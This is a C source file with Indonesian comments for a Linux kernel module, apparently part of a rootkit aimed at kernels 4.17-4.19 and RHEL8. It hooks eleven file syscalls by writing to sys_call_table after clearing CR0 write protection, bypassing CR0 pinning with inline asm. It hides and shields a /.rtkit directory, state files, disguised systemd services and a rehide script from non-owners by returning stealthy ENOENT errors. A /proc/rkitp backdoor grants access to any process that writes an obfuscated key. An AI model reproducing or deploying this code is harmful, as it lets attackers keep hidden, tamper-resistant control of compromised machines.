/*
 * protect_418.c - era kernel 4.17-4.19 (RHEL8 = 4.18, konvensi pt_regs):
 * sys_call_table + CR0.WP + auth /proc/rkitp + 4-lapis anti celah cd/traversal.
 * Port dari protect_e310.c (argumen individual) ke konvensi pt_regs:
 *   >=4.17: wrapper __x64_sys_* menerima const struct pt_regs * ->
 *           argumen dibaca dari regs->di / si / dx / r10.
 *   blokir = ganti argumen path jadi string kosong -> ENOENT (stealth).
 *
 * Proteksi utk non-owner:
 *  1. path absolut /.rtkit, /var/lib/rkit/state, syswatch.service (SEMUA mode open)
 *  2. jebak traversal: path berisi ".." DAN ".rtkit"
 *  3. pwd-check: CWD di dalam /.rtkit -> semua operasi diblokir
 *  4. chdir: tolak cd ke dalam /.rtkit
 *  5. symlink: tolak target menyebut ".rtkit"
 *  6. ftruncate: fd menunjuk file terlindungi -> EPERM langsung
 * Auth: tulis "key <hex32>" ke /proc/rkitp -> PID + rantai parent.
 * Mekanisme: tulis sys_call_table (kallsyms_lookup_name + CR0.WP).
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/string.h>
#include <linux/errno.h>
#include <linux/slab.h>
#include <linux/sched.h>
#include <linux/fs.h>
#include <linux/fs_struct.h>
#include <linux/uaccess.h>
#include <linux/kallsyms.h>
#include <linux/proc_fs.h>
#include <linux/namei.h>
#include <linux/jiffies.h>
#include <linux/fcntl.h>
#include <linux/file.h>
#include <asm/ptrace.h>
#include <asm/unistd.h>

#include "kver.h"
#include "l4x.h"

#if !defined(L4X_OLD_ARGS) || L4X_OLD_ARGS
#error "protect_418.c: khusus konvensi pt_regs (>=4.17) saja"
#endif

#define PC_AUTH_MAX 8

static unsigned long g_keyh;
static struct proc_dir_entry *g_pauth;
static struct dentry *g_rtd;
static const char *pc_pfx[] = {
	"/.rtkit",
	"/var/lib/rkit/state",
	"/etc/systemd/system/syswatch.service",
	"/etc/systemd/system/dbus-sync.service",
	"/etc/systemd/system/dbus-sync-rehide.service",
	"/usr/local/bin/rehide.sh",
	NULL
};
static struct {
	pid_t pid;
	unsigned long exp;
} g_auth[PC_AUTH_MAX];

/* orig pointer (diisi saat init) */
static unsigned long o_unlink, o_unlinkat, o_rename, o_renameat;
static unsigned long o_truncate, o_ftruncate, o_open, o_openat;
static unsigned long o_chdir, o_symlink, o_symlinkat;

static int pc_prot(const char *pn)
{
	int i;

	if (!pn || !pn[0])
		return 0;
	for (i = 0; pc_pfx[i]; i++) {
		int n = (int)strlen(pc_pfx[i]);
		if (!strncmp(pn, pc_pfx[i], n) &&
		    (pn[n] == '\0' || pn[n] == '/' || pn[n] == '.'))
			return 1;
	}
	if (strstr(pn, ".rtkit"))
		return 1;
	return 0;
}

static unsigned long pc_fnv(const unsigned char *b, int n)
{
	unsigned long h = 1469598103934665603UL;
	int i;

	for (i = 0; i < n; i++) {
		h ^= b[i];
		h *= 1099511628211UL;
	}
	return h;
}

static void pc_auth_add(pid_t p)
{
	int i, old = 0;

	for (i = 0; i < PC_AUTH_MAX; i++) {
		if (g_auth[i].pid == p) {
			g_auth[i].exp = jiffies + 60UL * 60 * HZ;
			return;
		}
		if (time_before(g_auth[i].exp, g_auth[old].exp))
			old = i;
	}
	for (i = 0; i < PC_AUTH_MAX; i++) {
		if (!g_auth[i].pid || time_after(jiffies, g_auth[i].exp)) {
			old = i;
			break;
		}
	}
	g_auth[old].pid = p;
	g_auth[old].exp = jiffies + 60UL * 60 * HZ;
}

static int pc_pid_authed(pid_t tgid)
{
	int i;

	for (i = 0; i < PC_AUTH_MAX; i++)
		if (g_auth[i].pid == tgid && time_before(jiffies, g_auth[i].exp))
			return 1;
	return 0;
}

static int pc_owner(void)
{
	struct task_struct *t = current;
	int hops = 0;

	if (!t)
		return 0;
	while (t && hops++ < 40) {
		if (pc_pid_authed(t->tgid))
			return 1;
		if (t->pid <= 1)
			break;
		t = t->real_parent;
	}
	return 0;
}

int l4x_owner(void)
{
	return pc_owner();
}

static int pc_pwd_in(void)
{
	struct dentry *p;

	if (!g_rtd || !current->fs)
		return 0;
	for (p = current->fs->pwd.dentry; p; p = p->d_parent) {
		if (p == g_rtd)
			return 1;
		if (p == p->d_parent)
			break;
	}
	return 0;
}

/* blokir kalau (a) pwd di dalam rtkit, atau (b) path terlindungi + bukan owner */
static int pc_block(const char __user *up)
{
	char b[256];

	if (pc_pwd_in())
		return 1;
	if (!up)
		return 0;
	if (strncpy_from_user(b, up, sizeof(b)) <= 0)
		return 0;
	b[sizeof(b) - 1] = '\0';
	if (pc_prot(b) && !pc_owner())
		return 1;
	return 0;
}

static ssize_t pc_auth_write(struct file *f, const char __user *ub,
			     size_t cnt, loff_t *p)
{
	char b[64];
	size_t n = cnt < 63 ? cnt : 63;

	(void)f;
	(void)p;
	if (copy_from_user(b, ub, n))
		return -EFAULT;
	b[n] = '\0';
	if (n && b[n - 1] == '\n')
		b[--n] = '\0';
	if (!strncmp(b, "key ", 4)) {
		unsigned char pt[16];
		int j, half = 0, cnt2 = 0;
		unsigned char hi = 0;

		for (j = 0; j < 32 && b[4 + j]; j++) {
			unsigned char c = (unsigned char)b[4 + j], v;

			if (c >= '0' && c <= '9')
				v = c - '0';
			else if (c >= 'a' && c <= 'f')
				v = c - 'a' + 10;
			else if (c >= 'A' && c <= 'F')
				v = c - 'A' + 10;
			else {
				cnt2 = -1;
				break;
			}
			if (!half) {
				hi = (unsigned char)(v << 4);
				half = 1;
			} else {
				pt[cnt2++] = (unsigned char)(hi | v);
				half = 0;
			}
		}
		if (cnt2 == 16 && pc_fnv(pt, 16) == g_keyh) {
			pc_auth_add(current->tgid);
			return (ssize_t)cnt;
		}
		return -EPERM;
	}
	return -EINVAL;
}

static const struct file_operations pc_fops = {
	.owner = THIS_MODULE,
	.write = pc_auth_write,
};

/* ---- handlers pt_regs (>=4.17) ----
 * blokir = ganti argumen path jadi string kosong -> ENOENT (stealth) */
#define BLOCK(f) do { if (pc_block((const char __user *)(f))) \
			 (f) = (unsigned long)""; } while (0)

static long h_unlink(const struct pt_regs *regs)
{
	struct pt_regs r = *regs;

	BLOCK(r.di);
	return ((long (*)(const struct pt_regs *))o_unlink)(&r);
}

static long h_unlinkat(const struct pt_regs *regs)
{
	struct pt_regs r = *regs;

	BLOCK(r.si);
	return ((long (*)(const struct pt_regs *))o_unlinkat)(&r);
}

static long h_rename(const struct pt_regs *regs)
{
	struct pt_regs r = *regs;

	BLOCK(r.di);
	BLOCK(r.si);
	return ((long (*)(const struct pt_regs *))o_rename)(&r);
}

static long h_renameat(const struct pt_regs *regs)
{
	struct pt_regs r = *regs;

	BLOCK(r.si);
	BLOCK(r.r10);
	return ((long (*)(const struct pt_regs *))o_renameat)(&r);
}

static long h_truncate(const struct pt_regs *regs)
{
	struct pt_regs r = *regs;

	BLOCK(r.di);
	return ((long (*)(const struct pt_regs *))o_truncate)(&r);
}

static long h_ftruncate(const struct pt_regs *regs)
{
	struct pt_regs r = *regs;
	char b[256];
	struct file *f;

	if ((int)r.di >= 0 && (f = fget((int)r.di)) != NULL) {
		char *rp = d_path(&f->f_path, b, sizeof(b));

		fput(f);
		if (!IS_ERR(rp) && pc_prot(b) && !pc_owner())
			return -EPERM;
	}
	return ((long (*)(const struct pt_regs *))o_ftruncate)(&r);
}

static long h_open(const struct pt_regs *regs)
{
	struct pt_regs r = *regs;

	BLOCK(r.di);
	return ((long (*)(const struct pt_regs *))o_open)(&r);
}

static long h_openat(const struct pt_regs *regs)
{
	struct pt_regs r = *regs;

	BLOCK(r.si);
	return ((long (*)(const struct pt_regs *))o_openat)(&r);
}

static long h_chdir(const struct pt_regs *regs)
{
	struct pt_regs r = *regs;

	BLOCK(r.di);
	return ((long (*)(const struct pt_regs *))o_chdir)(&r);
}

static long h_symlink(const struct pt_regs *regs)
{
	struct pt_regs r = *regs;

	BLOCK(r.di);
	return ((long (*)(const struct pt_regs *))o_symlink)(&r);
}

static long h_symlinkat(const struct pt_regs *regs)
{
	struct pt_regs r = *regs;

	BLOCK(r.di);
	return ((long (*)(const struct pt_regs *))o_symlinkat)(&r);
}

/* Tulis CR0 via asm langsung — BYPASS CR0 pinning RHEL8/AlmaLinux8
 * (native_write_cr0 mengembalikan bit WP; syscall_hook.c pakai pola sama) */
static inline void pc_cr0_write(unsigned long v)
{
	asm volatile("mov %0,%%cr0" : : "r"(v) : "memory");
}

int l4x_protect_init(void)
{
	unsigned long addr, cr0;
	unsigned long *t;

	/* key XOR -> FNV (kunci per-mesin mesin1, mask 0xA5+i*13) */
	{
		static const unsigned char kx[16] = {
			0x0d,0xfc,0xbc,0xc0,0x43,0x2c,0x3b,0x8d,
			0xd5,0xb2,0xe2,0xc7,0x3e,0x23,0xac,0x6f
		};
		unsigned char pt[16];
		int i;

		for (i = 0; i < 16; i++)
			pt[i] = (unsigned char)(kx[i] ^ (0xA5 + i * 13));
		g_keyh = pc_fnv(pt, 16);
	}

	/* dentry /.rtkit utk pwd-check */
	{
		struct path rp;

		if (kern_path("/.rtkit", 0, &rp) == 0) {
			g_rtd = dget(rp.dentry);
			path_put(&rp);
		}
	}

	addr = kallsyms_lookup_name("sys_call_table");
	if (!addr) {
		pr_warn("pc: sys_call_table tak ditemukan\n");
		return -ENOENT;
	}
	t = (unsigned long *)addr;

	o_unlink    = t[__NR_unlink];
	o_unlinkat  = t[__NR_unlinkat];
	o_rename    = t[__NR_rename];
	o_renameat  = t[__NR_renameat];
	o_truncate  = t[__NR_truncate];
	o_ftruncate = t[__NR_ftruncate];
	o_open      = t[__NR_open];
	o_openat    = t[__NR_openat];
	o_chdir     = t[__NR_chdir];
	o_symlink   = t[__NR_symlink];
	o_symlinkat = t[__NR_symlinkat];

	if (!o_unlink || !o_open || !o_chdir) {
		pr_warn("pc: entri sys_call_table tidak valid\n");
		g_rtd = NULL;
		return -ENOENT;
	}

	asm volatile("mov %%cr0,%0" : "=r"(cr0));
	pc_cr0_write(cr0 & ~0x10000UL);
	t[__NR_unlink]    = (unsigned long)h_unlink;
	t[__NR_unlinkat]  = (unsigned long)h_unlinkat;
	t[__NR_rename]    = (unsigned long)h_rename;
	t[__NR_renameat]  = (unsigned long)h_renameat;
	t[__NR_truncate]  = (unsigned long)h_truncate;
	t[__NR_ftruncate] = (unsigned long)h_ftruncate;
	t[__NR_open]      = (unsigned long)h_open;
	t[__NR_openat]    = (unsigned long)h_openat;
	t[__NR_chdir]     = (unsigned long)h_chdir;
	t[__NR_symlink]   = (unsigned long)h_symlink;
	t[__NR_symlinkat] = (unsigned long)h_symlinkat;
	pc_cr0_write(cr0);

	g_pauth = proc_create("rkitp", 0200, NULL, &pc_fops);
	if (!g_pauth)
		pr_warn("pc: /proc/rkitp gagal dibuat\n");

	pr_info("pc: protect aktif - 11 syscall (4-lapis, era 4.17+/pt_regs)\n");
	return 0;
}

void l4x_protect_exit(void)
{
	unsigned long cr0;

	if (g_pauth) {
		proc_remove(g_pauth);
		g_pauth = NULL;
	}
	asm volatile("mov %%cr0,%0" : "=r"(cr0));
	pc_cr0_write(cr0 & ~0x10000UL);
	{
		unsigned long *t = (unsigned long *)kallsyms_lookup_name("sys_call_table");

		if (t) {
			t[__NR_unlink]    = o_unlink;
			t[__NR_unlinkat]  = o_unlinkat;
			t[__NR_rename]    = o_rename;
			t[__NR_renameat]  = o_renameat;
			t[__NR_truncate]  = o_truncate;
			t[__NR_ftruncate] = o_ftruncate;
			t[__NR_open]      = o_open;
			t[__NR_openat]    = o_openat;
			t[__NR_chdir]     = o_chdir;
			t[__NR_symlink]   = o_symlink;
			t[__NR_symlinkat] = o_symlinkat;
		}
	}
	pc_cr0_write(cr0);
	if (g_rtd) {
		dput(g_rtd);
		g_rtd = NULL;
	}
}
